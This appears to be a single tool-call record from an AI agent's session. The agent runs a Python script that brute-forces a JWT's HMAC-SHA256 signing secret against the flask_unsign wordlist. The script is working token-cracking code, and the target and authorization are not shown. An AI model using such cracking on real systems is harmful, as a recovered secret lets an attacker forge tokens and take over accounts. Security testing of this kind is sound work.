# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'EOF'\nimport hmac, hashlib, base64, sys\njwt = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjoxMDAzMiwidXNlcl90eXBlIjoiY3VzdG9tZXIifQ.ubKxvL3U9FouYhgqbsNNfV7C6iaVCJ83foZ1bq8roEs'\nh, p, s = jwt.split('.')\nmsg = f'{h}.{p}'.encode()\nwant = s.encode()\nwl = '/home/djx/.local/lib/python3.10/site-packages/flask_unsign_wordlist/wordlists/all.txt'\nfound = None\nn = 0\nfor line in open(wl, 'rb'):\n    w = line.rstrip(b'\\n').rstrip(b'\\r')\n    n += 1\n    sig = base64.urlsafe_b64encode(hmac.new(w, msg, hashlib.sha256).digest()).rstrip(b'=')\n    if sig == want:\n        found = w.decode('utf-8', 'replace')\n        break\nprint('attempts', n, 'found:', found)\nEOF","timeout":300},"identifier":"brute_jwt_all_dict"}
```

